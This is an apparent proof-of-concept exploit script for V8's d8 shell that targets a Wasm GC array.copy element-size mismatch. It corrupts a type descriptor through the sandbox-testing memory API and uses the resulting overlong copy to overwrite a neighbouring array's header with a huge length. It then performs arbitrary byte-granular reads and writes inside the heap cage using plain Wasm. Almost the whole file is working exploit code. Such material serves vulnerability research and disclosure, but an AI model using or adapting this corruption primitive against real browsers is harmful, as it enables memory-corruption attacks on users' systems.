// Test-API-only escalation probe for the V8 15.8.62.94 Wasm GC array.copy
// TypeInfo/stride mismatch. Run only in isolated x64 d8 with
// --sandbox-testing + --allow-natives-syntax (v8_enable_memory_corruption_api).
//
// 1) Confirm the reference-slot helper writes 4 bytes per element while the Map
//    stride stays 1 byte, so the copy spans 4x the physical payload.
// 2) Aim that write at the header of the neighbour allocated right after the
//    destination array: restore its Map from the source array's bytes and give
//    it an oversized length.
// 3) Afterwards use only Wasm/JS: the enlarged length is a byte-granular window.

d8.file.execute('pocs/lib/wasm-module-builder.js');

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.MemoryView !== 'function') {
  throw new Error('requires the sandbox-testing memory corruption API');
}

const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
const off = (o) => Sandbox.getAddressOf(o);
const r32 = (o) => memory.getUint32(o, true);
const w32 = (o, v) => memory.setUint32(o, v, true);
const r8 = (o) => memory.getUint8(o);

const builder = new WasmModuleBuilder();
const $u8 = builder.addArray(kWasmI8, {mutability: true});
const $ref = builder.addArray(kWasmExternRef, {mutability: true});
const refT = wasmRefType($u8);

builder.addFunction('alloc_u8', makeSig([kWasmI32], [refT]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $u8])
    .exportFunc();
builder.addFunction('alloc_ref', makeSig([kWasmI32], [wasmRefType($ref)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $ref])
    .exportFunc();
builder.addFunction('copy_u8',
    makeSig([refT, kWasmI32, refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kExprLocalGet, 3, kExprLocalGet, 4, kGCPrefix, kExprArrayCopy,
              $u8, $u8])
    .exportFunc();
builder.addFunction('get_u8', makeSig([refT, kWasmI32], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kGCPrefix, kExprArrayGetU,
              $u8])
    .exportFunc();
builder.addFunction('set_u8', makeSig([refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kGCPrefix, kExprArraySet, $u8])
    .exportFunc();
builder.addFunction('len_u8', makeSig([refT], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayLen])
    .exportFunc();

const x = builder.instantiate().exports;
const src = x.alloc_u8(512);
const A = x.alloc_u8(64);
const B = x.alloc_u8(64);
const W = x.alloc_u8(65536);
const refProbe = x.alloc_ref(1);

const oSrc = off(src), oA = off(A), oB = off(B), oW = off(W);
print('LAYOUT src=' + oSrc + ' A=' + oA + ' B=' + oB + ' W=' + oW +
      ' ref=' + off(refProbe));

// Determine the WasmArray header size from behaviour, not from an assumption.
x.set_u8(A, 0, 0x5a);
let header = -1;
for (let h = 0; h <= 32; h++) {
  if (r8(oA + h) === 0x5a) { header = h; break; }
}
if (header < 0) throw new Error('header not found');

const mapA = r32(oA), mapB = r32(oB), lenB = r32(oB + 4);
print('GEOMETRY header=' + header + ' deltaAB=' + (oB - oA) +
      ' deltaBW=' + (oW - oB) + ' lenSmiA=' + r32(oA + 4) +
      ' sameMap=' + (mapA === mapB) + ' mapB=' + mapB + ' lenSmiB=' + lenB);

// Payload offset inside A's element area that lands on B's Map field.
const target = oB - oA - header;
if (target + 8 > 4 * A.length || target + 8 > src.length) {
  throw new Error('victim not adjacent enough: target=' + target);
}
const n = Math.max(21, Math.ceil((target + 8) / 4) + 2);
print('AIM target=' + target + ' copyLength=' + n + ' span=' + (4 * n));

// CONTROL and span calibration: with the untouched i8 TypeInfo, measure how many
// contiguous bytes one helper call actually writes past the element area.
for (let i = 0; i < src.length; i++) x.set_u8(src, i, 0x11);
for (let i = 0; i < A.length; i++) x.set_u8(A, i, 0xaa);
x.copy_u8(A, 0, src, 0, n);
let span = 0;
while (span < 400 && r8(oA + header + span) === 0x11) span++;
print('CONTROL untouched=' + (r32(oB) === mapB && r32(oB + 4) === lenB) +
      ' measuredSpan=' + span + ' spanIf4x=' + (4 * n) + ' spanIf1x=' + (n + 3));
if (span < target + 8) {
  throw new Error('copy does not reach the neighbour: span=' + span);
}

%WasmTierUpFunction(x.copy_u8);
print('CONTROL top-tier requested for copy_u8');

// Read the externref encoding from a real ref array, then rewrite only the
// shared i8 WasmTypeInfo element type. The i8 Map stride byte stays 1.
const refTi = r32(r32(off(refProbe)) + 0x14);
const refElem = r32(refTi + 0x8);
const ti = r32(mapA + 0x14);
const oldElem = r32(ti + 0x8);

const kHuge = 0x01000000;          // 16 MiB elements
const hugeSmi = kHuge * 2;         // Smi encoding
for (let i = 0; i < target + 16; i++) x.set_u8(src, i, 0);
for (let i = 0; i < 4; i++) {
  x.set_u8(src, target + i, (mapB >>> (8 * i)) & 0xff);
  x.set_u8(src, target + 4 + i, (hugeSmi >>> (8 * i)) & 0xff);
}
print('CORRUPT elem ' + oldElem + ' -> ' + refElem + ' (Map stride still 1)');
w32(ti + 0x8, refElem);

print('TRIGGER reference-slot array.copy length=' + n);
x.copy_u8(A, 0, src, 0, n);

const mapAfter = r32(oB), lenAfter = r32(oB + 4);
print('AFTER mapRestored=' + (mapAfter === mapB) +
      ' lengthHijacked=' + (lenAfter === hugeSmi) +
      ' mapB=' + mapAfter + ' lenSmiB=' + lenAfter);
if (mapAfter !== mapB || lenAfter !== hugeSmi) {
  throw new Error('header hijack did not land as predicted');
}

// From here on: no MemoryView, no corruptObjectField, plain Wasm only.
print('WASM len_u8(B)=' + x.len_u8(B) + ' expected=' + kHuge);

const iFar = (oW - oB) + (W.length - 1);
const addr = oB + header + iFar;
const mem = r8(addr);
const wasm = x.get_u8(B, iFar) & 0xff;
print('FAR_READ index=' + iFar + ' addr=' + addr + ' wasm=' + wasm +
      ' memview=' + mem + ' match=' + (wasm === mem));

const marker = (mem + 0x41) & 0xff;
x.set_u8(B, iFar, marker);
print('FAR_WRITE addr=' + addr + ' wrote=' + marker + ' observed=' + r8(addr) +
      ' match=' + (r8(addr) === marker));

print('CEILING offsets are cage-relative compressed pointers; span=' + kHuge +
      ' bytes; no out-of-cage access attempted');
print('DONE_NO_CRASH');
